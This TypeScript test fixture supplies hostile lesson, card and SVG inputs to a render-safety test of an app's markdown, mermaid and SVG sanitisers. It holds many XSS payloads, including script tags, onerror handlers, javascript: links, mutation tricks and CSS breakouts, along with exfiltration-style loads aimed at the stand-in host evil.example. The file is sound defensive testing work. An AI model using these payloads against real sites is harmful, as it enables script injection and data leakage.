/**
 * Hostile lesson / card / question text. render-safety.test.ts runs every row through the real <Markdown> pipeline
 * in Chrome. `kind` picks the renderer: a markdown block (default), a full lesson, inline, a cloze front/back, or
 * "raw" (HTML handed straight to the sanitiser, as if a renderer had let it through). `pwn` must never run, and
 * no request may leave for evil.example.
 */
export interface Hostile {
  name: string;
  source: string;
  kind?: "block" | "lesson" | "inline" | "clozeFront" | "clozeBack" | "raw";
}

const P = "window.__pwned=1";
const mermaid = (body: string) => "```mermaid\n" + body + "\n```";
const flow = "flowchart TD\n  A[one] --> B[two]";

const TAG = `#60;img src=https://evil.example/t onerror=${P}#62; &lt;img src=https://evil.example/u onerror=${P}&gt;`;
const entityDiagrams: Hostile[] = Object.entries({
  sequence: `sequenceDiagram\n  participant A as ${TAG}\n  A->>A: ${TAG}\n  Note over A: ${TAG}`,
  state: `stateDiagram-v2\n  state "${TAG}" as s\n  [*] --> s: ${TAG}`,
  class: `classDiagram\n  class A["${TAG}"]\n  A : ${TAG}\n  A --> B : ${TAG}`,
  er: `erDiagram\n  A["${TAG}"] ||--o{ B : "${TAG}"`,
  mindmap: `mindmap\n  root(("${TAG}"))\n    ["${TAG}"]`,
}).map(([type, body]) => ({ name: `mermaid ${type} label entities`, source: mermaid(body) }));

export const HOSTILE: Hostile[] = [
  ...entityDiagrams,
  // scripts and handlers
  { name: "script tag", source: `<script>${P}</script>` },
  { name: "img onerror", source: `<img src=x onerror="${P}">` },
  { name: "details ontoggle", source: `<details open ontoggle="${P}"><summary>s</summary>t</details>` },
  { name: "svg onload", source: `<svg onload="${P}"><script>${P}</script><circle r=9 /></svg>` },
  { name: "math payload", source: `<math><mtext><table><mglyph><style><img src=x onerror="${P}">` },
  { name: "noscript mutation", source: `<noscript><p title="</noscript><img src=x onerror=${P}>">` },
  { name: "template and comment", source: `<template><img src=x onerror=${P}></template><!--<img src=x onerror=${P}>-->` },
  // links
  { name: "javascript link", source: `[x](javascript:${P})` },
  { name: "javascript entity link", source: `<a href="jav&#x09;ascript:${P}">x</a> <a href="&#106;avascript:${P}">y</a>` },
  { name: "data link", source: `[x](data:text/html;base64,PHNjcmlwdD4=) <a href="vbscript:x">v</a>` },
  { name: "protocol-relative and backslash links", source: `[a](//evil.example/a) <a href="/\\evil.example">b</a> <a href="\\\\evil.example">c</a>` },
  { name: "own-origin non-lesson links", source: `[a](/api/backup) [b](http://app.test/api/login) [c](/library/../api/backup) [d](relative) [e](/content-assets/x.svg)` },
  { name: "authored target and rel", source: `<a href="https://evil.example" target="_top" rel="opener" ping="https://evil.example/p" download>x</a>` },
  { name: "lesson links keep", source: `[a](/library/be-01) [b](#top) [c](https://example.com) [d](mailto:a@b.co)` },
  // clobbering, overlay, style
  { name: "id and name clobbering", source: `<p id="root">a</p><a id="sentinel" name="location">b</a><img name="getElementById" src="/content-assets/a.png">` },
  { name: "overlay through app classes", source: `<div class="fixed inset-0 z-50 bg-bg">cover</div><span class="gloss-pop">x</span><code class="language-x fixed inset-0">y</code>` },
  { name: "style tag and attribute", source: `<style>body{display:none}</style><div style="position:fixed;inset:0;background:url(https://evil.example/s)">x</div>` },
  { name: "fence language as classes", source: "```fixed inset-0\nx\n```\n\n```x\"onmouseover=\"window.__pwned=1\ny\n```" },
  // forms and controls
  { name: "form controls", source: `<form action="https://evil.example"><input name=password><textarea></textarea><select><option>a</option></select><button formaction="https://evil.example">go</button></form>` },
  { name: "button wrapping payload", source: `<button><img src="https://evil.example/b" onerror="${P}"><button class="gloss"><a href="javascript:${P}">x</a></button></button>` },
  { name: "fake gloss with extras", source: `<button type="button" class="gloss" data-meaning="m" style="position:fixed" id="x" formaction="//evil.example" data-x="1">w</button>` },
  { name: "task list", source: `- [x] done\n- [ ] todo` },
  // remote loads
  { name: "remote markdown image", source: `![t](https://evil.example/pixel.png) ![d](data:image/png;base64,AAAA) ![a](/api/backup)` },
  { name: "table background, poster, srcset", source: `<table background="https://evil.example/t"><tr><td background="https://evil.example/d">x</td></tr></table><video poster="https://evil.example/p" src="https://evil.example/v"></video><img src="/content-assets/a.png" srcset="https://evil.example/s 2x"><picture><source srcset="https://evil.example/p"><img src="/content-assets/b.png"></picture>` },
  { name: "base, meta, link, iframe, object", source: `<base href="https://evil.example/"><meta http-equiv=refresh content="0;url=https://evil.example"><link rel=stylesheet href="https://evil.example/c"><iframe src="https://evil.example"></iframe><object data="https://evil.example/o"></object><embed src="https://evil.example/e">` },
  // broken markup and placeholders inside attributes
  { name: "unclosed tags", source: `<div><a href="javascript:${P}"><b><img src=x onerror=${P}` },
  { name: "unclosed attribute", source: `<p title="abc><img src=x onerror=${P}>\n\ntext" <script>${P}` },
  { name: "cloze inside attribute", kind: "clozeFront", source: `[x](https://example.com "{{c1:: onmouseover=${P} x}}") ![{{c1::" onerror="${P}}}](/content-assets/a.png)` },
  { name: "cloze revealed html", kind: "clozeBack", source: `{{c1::<img src=x onerror=${P}>}}` },
  { name: "gloss fields", kind: "lesson", source: `{"><img src=x onerror=${P}>|"><script>${P}</script>|<b onmouseover=${P}>}` },
  { name: "wikilink label", kind: "lesson", source: `[[be-01|<img src=x onerror=${P}>]] [[be-02|a](javascript:${P})]]` },
  { name: "inline choice", kind: "inline", source: `<img src=x onerror=${P}> [l](https://evil.example) <button>b</button> <div class="mermaid-block"><pre>x</pre></div>` },
  { name: "raw html past the renderer", kind: "raw", source: `<a href="javascript:${P}" class="btn-primary">a</a><iframe srcdoc="<script>parent.__pwned=1</script>"></iframe><div id=x style="color:red" onclick="${P}" data-x=1 aria-label=y>z</div>` },
  // mermaid
  { name: "mermaid click and href", source: mermaid(`${flow}\n  click A href "javascript:${P}"\n  click B call window.alert()`) },
  { name: "mermaid click external", source: mermaid(`${flow}\n  click A "https://evil.example" _blank`) },
  { name: "mermaid init directive", source: mermaid(`%%{init: {"securityLevel":"loose","htmlLabels":true,"themeCSS":"* { background: url(https://evil.example/c) }"}}%%\n${flow}`) },
  { name: "mermaid unclosed and split directive", source: mermaid(`%%{init: {"securityLevel":"loose"}\n${flow}`) },
  { name: "mermaid nested directive", source: mermaid(`%%%%{x}%%{init: {"themeCSS":"body{display:none}"}}%%\n${flow}`) },
  { name: "mermaid frontmatter config", source: mermaid(`---\nconfig:\n  securityLevel: loose\n  themeCSS: "body { display: none }"\n---\n${flow}`) },
  { name: "mermaid label html", source: mermaid(`flowchart TD\n  A["<img src='https://evil.example/l' onerror='${P}'>"] --> B["<script>${P}</script>"]`) },
  { name: "mermaid label entities", source: mermaid(`flowchart TD\n  A["#60;img src=https://evil.example/e onerror=${P}#62;"] --> B["&lt;img src=x&gt;"]`) },
  { name: "mermaid markdown image", source: mermaid('flowchart TD\n  A["`![i](https://evil.example/m.png)`"] --> B') },
  { name: "mermaid image shape", source: mermaid(`flowchart TD\n  A@{ img: "https://evil.example/shape.png", w: 60, h: 60 }`) },
  { name: "mermaid escaped image shape", source: mermaid(`flowchart TD\n  A@{ "\\x69mg": "https://evil.example/shape2.png" }`) },
  { name: "mermaid style url", source: mermaid(`${flow}\n  style A fill:url(https://evil.example/f)\n  classDef k fill:url(//evil.example/k)\n  class B k`) },
  { name: "mermaid escaped style url", source: mermaid(`${flow}\n  style A fill:\\75rl(https://evil.example/g)`) },
  { name: "mermaid css breakout", source: mermaid(`${flow}\n  classDef k fill:red}body{display:none\n  class A k`) },
  { name: "mermaid overlay style", source: mermaid(`${flow}\n  style A position:fixed,width:100vw,height:100vh\n  classDef fixed position:fixed,top:0,left:0\n  A:::fixed`) },
  { name: "mermaid app classes", source: mermaid(`${flow}\n  class A fixed\n  B:::gloss-pop`) },
  { name: "mermaid sequence links and properties", source: mermaid(`sequenceDiagram\n  participant A\n  link A: x @ javascript:${P}\n  links A: {"y": "https://evil.example/y"}\n  A->>A: hi`) },
  { name: "mermaid actor icon", source: mermaid(`sequenceDiagram\n  participant A\n  properties A: {"icon": "https://evil.example/icon.png"}\n  A->>A: hi`) },
  { name: "mermaid C4 link", source: mermaid(`C4Context\n  Person(a, "A", $link="javascript:${P}")\n  System(b, "B", $link="https://evil.example")`) },
  { name: "mermaid classDiagram link", source: mermaid(`classDiagram\n  class A\n  link A "javascript:${P}"\n  click A href "https://evil.example"`) },
  { name: "mermaid gantt click", source: mermaid(`gantt\n  section s\n  t :a1, 2026-01-01, 1d\n  click a1 href "javascript:${P}"`) },
  { name: "mermaid C4 sprite and style", source: mermaid(`C4Context\n  System(b, "B", $sprite="https://evil.example/s.png")\n  UpdateElementStyle(b, $bgColor="\\75rl(https://evil.example/bg)")`) },
  { name: "mermaid sequence rect url", source: mermaid(`sequenceDiagram\n  rect \\75rl(https://evil.example/rect)\n  A->>B: hi\n  end`) },
  { name: "raw mermaid-block", source: `<div class="mermaid-block"><pre><code class="language-mermaid">%%{init: {"securityLevel":"loose"}}%%\nflowchart TD\n  A["&lt;img src=https://evil.example/r onerror=${P}&gt;"]\n  click A href "javascript:${P}"</code></pre></div>` },
  { name: "raw mermaid-block with fake svg", source: `<div class="mermaid-block"><div class="mermaid-svg"><svg><a href="javascript:${P}"><text>t</text></a></svg></div><pre>flowchart TD\n A-->B</pre></div>` },
];

/** Handed to the SVG sanitiser as if mermaid had returned them for render id "m1". */
export const HOSTILE_SVG: string[] = [
  `<svg id="m1"><script>window.__pwned=1</script><g onclick="window.__pwned=1"><text>a</text></g></svg>`,
  `<svg id="m1"><a href="javascript:window.__pwned=1"><text>a</text></a><a xlink:href="https://evil.example"><rect width="9" height="9"/></a></svg>`,
  `<svg id="m1"><image href="https://evil.example/i"/><filter><feImage href="https://evil.example/f"/></filter><use href="https://evil.example/u#a"/></svg>`,
  `<svg id="m1"><a><animate attributeName="href" to="javascript:window.__pwned=1"/><set attributeName="href" to="javascript:window.__pwned=1"/><text>a</text></a></svg>`,
  `<svg id="m1"><rect fill="url(https://evil.example/a#b)" filter="url(//evil.example/f)" style="background-image:url(https://evil.example/s)" cursor="\\75rl(https://evil.example/c), auto" width="9" height="9"/></svg>`,
  `<svg id="m1"><style>@import url(https://evil.example/i.css); body{display:none} #m1 ~ p{display:none} #m1 + div{display:none} #m10, body{color:red} #m1 rect{fill:url(https://evil.example/r)} @font-face{font-family:x;src:url(https://evil.example/font)} @media all{body{display:none}} #m1{ ~ p{display:none} } #m1 text{fill:red}</style><rect width="9" height="9"/><text>a</text></svg>`,
  `<svg id="m1"><foreignObject width="90" height="90"><div xmlns="http://www.w3.org/1999/xhtml"><img src="https://evil.example/h" onerror="window.__pwned=1"><iframe src="https://evil.example"></iframe><a href="https://evil.example">x</a><form action="https://evil.example"><input></form><style>body{display:none}</style><div style="position:fixed;top:0;left:0;width:100vw;height:100vh;background:red">cover</div></div></foreignObject></svg>`,
  `<svg id="m1"><foreignObject width="90" height="90"><div xmlns="http://www.w3.org/1999/xhtml"><style>#m1 p{content:"\\3c /style>\\3c img src=x onerror=window.__pwned=1>"}</style><p>x</p></div></foreignObject></svg>`,
  `<svg id="m1"><style>#m1 p{content:"\\3c /style>\\3c img src=x onerror=window.__pwned=1>"}</style><text>x</text></svg>`,
];
